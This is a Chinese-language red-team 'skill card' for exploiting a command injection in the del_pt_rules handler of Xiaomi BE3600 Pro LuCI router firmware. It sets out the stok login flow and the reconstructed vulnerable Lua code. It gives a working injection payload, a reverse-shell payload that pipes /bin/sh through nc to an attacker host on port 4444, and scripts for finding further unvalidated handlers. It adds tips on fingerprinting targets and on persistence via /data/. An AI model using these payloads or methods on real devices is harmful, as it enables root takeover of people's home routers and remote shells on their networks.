---
name: xiaomi-luci-stok-cmdi
aliases: ["小米路由命令注入", "路由器后台能打命令吗", "同类接口还有哪些能注入", "路由接口命令执行怎么测"]
description: "小米/OpenWrt LuCI stok 接口命令注入与同类接口防护缺口枚举。"
version: 1.0.0
revision_date: 2026-11-17
license: MIT
category: redteam
tags: [iot, xiaomi, luci, openwrt, cmdi, router, stok]
---

# 小米 / OpenWrt LuCI 后台命令注入

来源：`H-kiss-me/xiaomi-BE3600-Pro`（2026-11-09 推送）实测报告，小米全屋路由器 BE3600 Pro。

> 报告里的验证环境是**固件仿真**（响应头 `Server: BaseHTTP/0.6 Python/3.13.2`、测试机 `192.168.38.130:8888`），源码还原来自 `/usr/lib/lua/luci/controller/api/xqsystem.lua`。真机需用同一请求自行确认，固件版本未标注。

## 一、认证模型（所有小米路由通用）

```
POST /cgi-bin/luci/api/xqsystem/login
Content-Type: application/x-www-form-urlencoded

username=admin&logtype=2&nonce=0__<ts>_415&password=<sha256>&init=0

→ {"url":"/cgi-bin/luci/;stok=<TOKEN>/web/home","token":"<TOKEN>","code":0}
```

- 密码是客户端 SHA-256（结合 nonce + 时间戳派生），抓包重放即可，不需要逆向
- `stok` 就是会话令牌，后续所有管理接口都走 `/cgi-bin/luci/;stok=<TOKEN>/api/xqsystem/<handler>`
- 未登出则长期有效 → 拿到 stok 等于长期 root（令牌无短期过期）

## 二、注入点：del_pt_rules

```
GET /cgi-bin/luci/;stok=<TOKEN>/api/xqsystem/del_pt_rules?tgport=<INJ>&tgprotocol=tcp&export=2&exprotocol=tcp
```

源码（还原）：

```lua
local tgport     = luci.http.formvalue("tgport")
local tgprotocol = luci.http.formvalue("tgprotocol")
local export     = luci.http.formvalue("export")
local exprotocol = luci.http.formvalue("exprotocol")
local cmd = "/etc/firewall.d/firewall.trigger delpt"
    .. tgport .. "_" .. tgprotocol .. "_" .. export .. "_" .. exprotocol
XQFunction.forkExec(cmd)   -- → nixio.fork() + nixio.execp(cmd) → /bin/sh -c <string>
```

关键：`nixio.execp()` 传字符串时退化成 `/bin/sh -c`，shell 元字符全部生效。

## 三、Payload

```
tgport=1;id>/tmp/proof;#
```

URL 编码后：

```
?tgport=1%3Bid%3E%2Ftmp%2Fproof%3B%23&tgprotocol=tcp&export=2&exprotocol=tcp
```

服务端拼成：

```bash
/etc/firewall.d/firewall.trigger delpt1;id>/tmp/proof;#_tcp_2_tcp
```

`#` 把后面拼接的 `_tcp_2_tcp` 注释掉。响应 `{"code":0}`，然后读 `/tmp/proof` = `uid=0(root)`。

反弹：

```
tgport=1;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> 4444 >/tmp/f;#
```

## 四、为什么能绕过校验（本卡最值的复用点）

小米对 HTTP 参数有白名单校验 `XQParam.checkers.commonstr`（拒绝 `;`），但**不是自动挂钩**——handler 必须自己调 `XQParam.verify`。

| 接口 | 调 XQParam.verify | 可注入 |
|---|---|---|
| `add_pt_rules` | 是 | 否（`;` 被拦） |
| **`del_pt_rules`** | **否** | **是** |
| `set_pt_rules` | 疑似 | 待验 |

→ **通用打法：同一功能族里，增/删/改/查四个 handler，只要有一个漏调 verify，整族就可能有洞。** 别只看“目标参数是否过滤”，要看“这个 handler 有没有走校验”。

## 五、如何枚举同类 handler

```bash
# 1) 先把固件拉下来（真机情况）
adb pull /usr/lib/lua/luci/controller/api/ ./luci-api/ 2>/dev/null || \
  ssh root@<TARGET> 'cat /usr/lib/lua/luci/controller/api/xqsystem.lua' > xqsystem.lua

# 2) 列出所有 handler 与它们读的参数
grep -nE '^function |formvalue|XQParam\.verify|forkExec|exec|popen|os\.execute' xqsystem.lua

# 3) 找有 forkExec 写但无 XQParam.verify 的
awk '/^function/{fn=$0; v=0; e=0} /XQParam\.verify/{v=1} /forkExec|os\.execute/{e=1} /^end/{if(e&&!v)print fn; }' xqsystem.lua
```

对黑盒（没固件）：把同族接口都试一遍，看哪个对 `;` 的响应与别的不同（有的返回参数非法，有的 `{\"code\":0}`）。

## 六、小米/OpenWrt 通用面

| 面 | 路径 | 说明 |
|---|---|---|
| LuCI 登录 | `/cgi-bin/luci/api/xqsystem/login` | 非 Web 表单，直接 JSON |
| 会话 | `/cgi-bin/luci/;stok=<t>/api/xqsystem/*` | stok 在路径里，不是 cookie |
| 老 LuCI | `/cgi-bin/luci/;stok=<t>/admin/*` | 通用 OpenWrt 接口 |
| 本卡注入 | `.../api/xqsystem/del_pt_rules` | 权限 CWE-78 / CVSS 8.8（PR:L） |

**判定**：`curl -sI 'http://<IP>:8888/cgi-bin/luci/web'` 看是否 LuCI；`/cgi-bin/luci/api/xqsystem/login` 返回 `{"code":...}` 就是小米系。

## 坑

- 需要先有 stok（登录态）——所以弱口令/默认口令是前置，不是绕过的对象
- 端口常改（报告是 8888，默认一般是 80）
- 仿真环境与真机行为可能不同，`/tmp/proof` 在重启后消失，用 `/data/` 更持久
- 本地归档：`/root/absorb/cvebird/src/xiaomi_be3600.md`（19KB 全文，含 Burp 截图与请求原文）

## 相关卡

- `appliance-fleet-pentest` — 嵌入式设备群（GoIP/SIM box）
- `hypervisor-appliance-pentest` — 运维器具
- `cmdi-command-injection` — 通用命令注入
- `fiberhome-sr1041d` 类路由器预认证洞 — 库里未建卡，见 case 台账待挖项
